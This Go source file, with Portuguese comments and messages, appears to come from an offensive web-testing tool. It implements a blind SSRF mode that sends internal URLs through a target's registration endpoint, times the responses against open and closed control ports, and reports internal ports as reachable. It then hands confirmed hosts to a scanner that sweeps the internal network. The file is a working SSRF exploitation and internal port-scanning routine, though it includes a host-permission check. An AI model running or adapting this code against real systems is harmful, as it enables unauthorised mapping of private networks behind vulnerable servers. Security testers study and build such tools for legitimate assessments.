package main

import (
	"context"
	"fmt"
	"sort"
	"strconv"
	"strings"
	"time"
)

type amostra struct {
	Porta   int
	Ms      []float64
	Mediana float64
	Q1, Q3  float64
	Erros   int
	Aceitos int
}

func (a *amostra) calcular() {
	v := append([]float64(nil), a.Ms...)
	sort.Float64s(v)
	a.Mediana = percentil(v, 0.50)
	a.Q1 = percentil(v, 0.25)
	a.Q3 = percentil(v, 0.75)
}

func percentil(v []float64, p float64) float64 {
	if len(v) == 0 {
		return 0
	}
	if len(v) == 1 {
		return v[0]
	}
	pos := p * float64(len(v)-1)
	i := int(pos)
	f := pos - float64(i)
	if i+1 >= len(v) {
		return v[len(v)-1]
	}
	return v[i]*(1-f) + v[i+1]*f
}

func sobrepoe(a, b *amostra) bool { return a.Q1 <= b.Q3 && b.Q1 <= a.Q3 }

func medirPorta(ctx context.Context, e *enviador, o *opcoes, base destino, porta int, ponto string) *amostra {
	a := &amostra{Porta: porta}
	for i := 0; i < o.rep; i++ {
		if ctx.Err() != nil {
			break
		}
		nonce := novoNonce()
		u := fmt.Sprintf("%s://%s:%d%s", base.Scheme, base.Host, porta, "/cego/"+nonce)
		c := Candidato{Fam: "cego", Papel: "interno", URL: u, Nonce: nonce, Ponto: ponto}
		r := e.cadastrar(ctx, c)
		if r.Erro != "" {
			a.Erros++
			continue
		}
		a.Ms = append(a.Ms, float64(r.MS))
		if r.Aceito {
			a.Aceitos++
		}
		emit("urlcand", evt{"fam": "cego", "url": u, "nonce": nonce, "ponto": ponto,
			"aceito": r.Aceito, "status": r.Status, "len": r.Len, "ms": r.MS, "porta": porta})
	}
	a.calcular()
	return a
}

type resultadoCego struct {
	Aberta   *amostra
	Fechada  *amostra
	Testadas []*amostra
	Abertas  []int
	SemVer   []int
	Motivo   string
}

func rodarCego(ctx context.Context, e *enviador, o *opcoes, base destino, ponto string) *resultadoCego {
	r := &resultadoCego{}
	r.Aberta = medirPorta(ctx, e, o, base, o.ancora, ponto)
	r.Fechada = medirPorta(ctx, e, o, base, o.fechada, ponto)
	if len(r.Aberta.Ms) < 3 || len(r.Fechada.Ms) < 3 {
		r.Motivo = fmt.Sprintf("o par de controle não produziu amostra suficiente (%d e %d medidas úteis em %d repetições)",
			len(r.Aberta.Ms), len(r.Fechada.Ms), o.rep)
		return r
	}
	if sobrepoe(r.Aberta, r.Fechada) {
		r.Motivo = fmt.Sprintf(
			"SEM ORÁCULO: a âncora aberta (%d) e a porta fechada (%d) NÃO se separaram — "+
				"IQR [%.0f, %.0f] ms contra [%.0f, %.0f] ms, medianas %.0f e %.0f. "+
				"Sem separação entre as duas de CONTROLE, nenhuma medida sobre porta desconhecida "+
				"significa alguma coisa: o que se mediria seria ruído da rede, não estado da porta.",
			o.ancora, o.fechada, r.Aberta.Q1, r.Aberta.Q3, r.Fechada.Q1, r.Fechada.Q3,
			r.Aberta.Mediana, r.Fechada.Mediana)
		if r.Aberta.Aceitos == 0 || r.Fechada.Aceitos == 0 {
			r.Motivo += fmt.Sprintf(
				"\n        E o motivo aqui é outro, mais simples: o validador ACEITOU %d de %d "+
					"medidas na âncora e %d de %d na fechada. Cadastro recusado não disca porta "+
					"nenhuma — o que foi medido é o tempo do \"não\".",
				r.Aberta.Aceitos, len(r.Aberta.Ms), r.Fechada.Aceitos, len(r.Fechada.Ms))
		}
		return r
	}
	for _, p := range o.portas {
		if ctx.Err() != nil {
			break
		}
		if p == o.ancora || p == o.fechada {
			continue
		}
		a := medirPorta(ctx, e, o, base, p, ponto)
		r.Testadas = append(r.Testadas, a)
		if len(a.Ms) < 3 || sobrepoe(a, r.Fechada) {
			r.SemVer = append(r.SemVer, p)
			continue
		}
		dAberta := abs(a.Mediana - r.Aberta.Mediana)
		dFechada := abs(a.Mediana - r.Fechada.Mediana)
		if dAberta < dFechada {
			r.Abertas = append(r.Abertas, p)
		} else {
			r.SemVer = append(r.SemVer, p)
		}
	}
	return r
}

func abs(f float64) float64 {
	if f < 0 {
		return -f
	}
	return f
}

func (r *resultadoCego) resumo() string {
	var b strings.Builder
	fmt.Fprintf(&b, "controle: âncora %d  mediana %.0f ms  IQR [%.0f, %.0f]\n",
		r.Aberta.Porta, r.Aberta.Mediana, r.Aberta.Q1, r.Aberta.Q3)
	fmt.Fprintf(&b, "controle: fechada %d  mediana %.0f ms  IQR [%.0f, %.0f]\n",
		r.Fechada.Porta, r.Fechada.Mediana, r.Fechada.Q1, r.Fechada.Q3)
	for _, a := range r.Testadas {
		veredito := "sem veredito"
		for _, p := range r.Abertas {
			if p == a.Porta {
				veredito = "ABERTA"
			}
		}
		fmt.Fprintf(&b, "  %-6d mediana %.0f ms  IQR [%.0f, %.0f]  %s\n",
			a.Porta, a.Mediana, a.Q1, a.Q3, veredito)
	}
	return b.String()
}

func rodarModoCego(ctx context.Context, o *opcoes, base *Req, dest destino,
	ponto, portaTeste string, inicio time.Time) error {
	if ok, motivo := hostPermitido(dest.Host, nil); !ok {
		return fmt.Errorf("FREIO: %s", motivo)
	}
	if err := prepararCego(o, dest, portaTeste); err != nil {
		return err
	}

	env := novoEnviador(base, o)
	c := &corrida{o: o, ponto: ponto, Hits: map[string][]Hit{}, Classe: "não medida (modo cego)",
		ger: &gerador{dest: dest}}

	pf("urlbend %s (modo cego: oráculo de tempo, sem coletor)\n", version)
	pf("cadastro : %s\n", base.resumo())
	pf("ponto    : %s\n", ponto)
	pf("alvo     : %s\n\n", o.alvo)

	monta := func() Candidato {
		n := novoNonce()
		u := dest.Raw
		if strings.Contains(u, "?") {
			u += "&" + n
		} else {
			u += "?" + n
		}
		return Candidato{Fam: "cego-precondicao", Papel: "interno", URL: u, Nonce: n,
			Ponto: ponto, Controle: "c1-cego"}
	}
	r1 := env.cadastrar(ctx, monta())
	emitirCand(r1, "c1-cego")
	c.Res = append(c.Res, r1)
	if r1.Erro != "" {
		return fmt.Errorf("C1' FALHOU: o cadastro de controle deu erro de transporte (%s).\n"+
			"        Sem resposta do alvo não há tempo a medir.", r1.Erro)
	}
	if !r1.Aceito {
		return fmt.Errorf(
			"SEM ORÁCULO POSSÍVEL: o validador RECUSOU a escrita que você deu em -alvo.\n"+
				"        %s\n"+
				"        O modo cego mede o TEMPO da resposta do CADASTRO, e cadastro recusado não\n"+
				"        chega a discar porta nenhuma: o que se mediria era a velocidade de o\n"+
				"        validador dizer não, igual para porta aberta e para porta fechada.\n"+
				"        Rode primeiro SEM -cego, veja qual escrita o validador aceita, e volte\n"+
				"        com o -alvo naquela escrita — por exemplo:\n"+
				"          -alvo 'http://%s:PORT/'", linhaEvidencia(r1), v4Decimal(dest.V4))
	}
	c.Evidencia = append(c.Evidencia, "C1' escrita aceita: "+linhaEvidencia(r1))
	pf("C1' ok  : a escrita dada em -alvo é ACEITA (%d) — há o que medir\n", r1.Status)
	emit("filtroclass", evt{"classe": "não medida (modo cego)", "evidencia": c.Evidencia})

	rc := rodarCego(ctx, env, o, dest, ponto)
	if rc.Motivo != "" {
		return fmt.Errorf("%s", rc.Motivo)
	}
	pf("\n%s", rc.resumo())
	for _, p := range rc.Abertas {
		cmds := []string{linhaSSRFScan(base, ponto,
			fmt.Sprintf("%s://%s:PORT/", dest.Scheme, dest.Host))}
		c.achado("ssrf-porta-interna", "med",
			fmt.Sprintf("porta interna %d alcançável pelo SSRF (oráculo de tempo)", p),
			fmt.Sprintf("mediana %.0f ms contra %.0f ms da porta de controle FECHADA (%d) e %.0f ms da âncora ABERTA (%d), em %d repetições, sem sobreposição de IQR",
				medianaDe(rc.Testadas, p), rc.Fechada.Mediana, rc.Fechada.Porta,
				rc.Aberta.Mediana, rc.Aberta.Porta, o.rep),
			"", strconv.Itoa(p), cmds)
	}
	if len(rc.Abertas) > 0 {
		if u, ok := c.candidatoParaMotor(base, Resultado{
			Cand: Candidato{URL: dest.Scheme + "://" + dest.Host + "/"}}); ok {
			c.achado("ssrf-candidate", "info",
				"SSRF confirmada (cego): entrada para o ssrfscan varrer a rede interna",
				"", u, dest.Host, nil)
		}
	}
	if len(rc.SemVer) > 0 {
		pf("\nsem veredito (caíram na faixa de sobreposição do par de controle): %s\n", listaInts(rc.SemVer))
	}
	return encerrar(c, env, base, inicio, rc)
}
